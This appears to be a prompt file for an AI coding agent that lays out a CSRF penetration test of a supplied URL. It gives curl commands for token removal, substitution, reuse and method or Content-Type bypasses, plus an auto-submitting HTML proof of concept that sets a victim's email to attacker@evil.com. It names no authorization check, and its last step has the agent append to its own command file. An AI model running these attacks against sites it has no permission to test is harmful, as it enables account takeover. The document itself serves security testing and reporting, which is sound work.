# CSRF — Cross-Site Request Forgery

Target: $ARGUMENTS

Execute a full CSRF assessment. Only confirmed exploitable findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the project root: ./.claude/config.json
  If missing or unreadable, use built-in defaults:
  - reportDir         = ./reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "csrf"
- TARGET_URL    = $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- REPORT_BASE   = config.reportDir   # relative paths resolve against project root
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

Find state-changing endpoints that use cookies for auth:
- Account settings (change email, password, username)
- Password change / reset
- Profile update
- Payment / billing changes
- Add/remove trusted devices
- OAuth app authorization
- Admin actions
- Money transfer / order placement
- Delete account
- API key generation / revocation

---

## Phase 3 — Attack

### Test 1 — Token Presence Check
Fetch a state-changing form. Check if a CSRF token is present:
```bash
curl -s -b "session=YOUR_SESSION" https://target.com/settings | grep -iE "csrf|token|nonce|_token|authenticity"
```
No token in form = potential CSRF.

### Test 2 — Token Removal
Make the state-changing request without the CSRF token:
```bash
curl -s -X POST https://target.com/settings/email \
  -b "session=YOUR_SESSION" \
  -d "email=attacker@evil.com"
# If 200 and action succeeds = CSRF confirmed
```

### Test 3 — Token Substitution
Replace the CSRF token with a random value:
```bash
curl -s -X POST https://target.com/settings/email \
  -b "session=YOUR_SESSION" \
  -d "email=attacker@evil.com&csrf_token=AAAAAAAAAAAA"
```

### Test 4 — Same Token Reuse
Check if the same token can be used multiple times:
```bash
# Capture a valid token, use it twice
curl -s -X POST https://target.com/settings/email \
  -b "session=YOUR_SESSION" \
  -d "email=test1@evil.com&csrf_token=VALID_TOKEN"
curl -s -X POST https://target.com/settings/email \
  -b "session=YOUR_SESSION" \
  -d "email=test2@evil.com&csrf_token=VALID_TOKEN"
```

### Test 5 — Cross-User Token
Use a CSRF token from a different user's session:
```bash
# Get token from Account B, use with Account A's session
curl -s -X POST https://target.com/settings/email \
  -b "session=ACCOUNT_A_SESSION" \
  -d "email=attacker@evil.com&csrf_token=ACCOUNT_B_TOKEN"
```

### Test 6 — Method Bypass
Try GET for a POST-only action:
```bash
curl -s -b "session=YOUR_SESSION" "https://target.com/settings/email?email=attacker@evil.com"
```

### Test 7 — Content-Type Bypass
Change Content-Type to bypass SameSite/CSRF protection:
```bash
# Try text/plain instead of application/x-www-form-urlencoded
curl -s -X POST https://target.com/api/settings \
  -H "Content-Type: text/plain" \
  -b "session=YOUR_SESSION" \
  -d '{"email":"attacker@evil.com"}'
```

### Test 8 — SameSite Cookie Check
```bash
curl -s -I https://target.com/login | grep -i "set-cookie"
# Check if SameSite=Strict or SameSite=Lax is set on session cookies
# If SameSite is absent or None = CSRF may be viable
```

---

## Phase 4 — Confirm

Confirmed only if:
1. State-changing request succeeds without valid CSRF token
2. The action actually takes effect (email changed, setting updated)
3. Session cookies are used for auth (not bearer tokens — Bearer token APIs are not CSRF-vulnerable)

---

## Phase 5 — Report

No confirmed findings: print "No confirmed CSRF on {TARGET_DOMAIN}" and stop.

Write to REPORT_FILE:

```markdown
# CSRF — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{Which action is vulnerable, what attacker can do}

## Vulnerable Endpoint
{URL + method}

## Proof of Concept

### Curl Command (no CSRF token, succeeds)
```bash
{exact curl command}
```

### Raw HTTP Request
```
{full request without token}
```

### HTML PoC
```html
<html>
<body>
<form action="https://target.com/settings/email" method="POST">
  <input type="hidden" name="email" value="attacker@evil.com"/>
  <input type="submit" value="Click me"/>
</form>
<script>document.forms[0].submit();</script>
</body>
</html>
```

## Impact
{Concrete — "An attacker can change the email of any logged-in user who visits a malicious page, enabling full account takeover via password reset to the new email"}

## Severity Rationale
- H1 Scale: {rating}
- CVSS v3: {vector} — Score: {score}

## Remediation
Implement synchronizer token pattern. Set SameSite=Strict on session cookies. Verify Origin/Referer headers for sensitive actions.
```

---

## Phase 6 — Self-Update

Append new confirmed bypass techniques to C:\Users\Harikrishna_Valugond\.claude\commands\csrf.md.
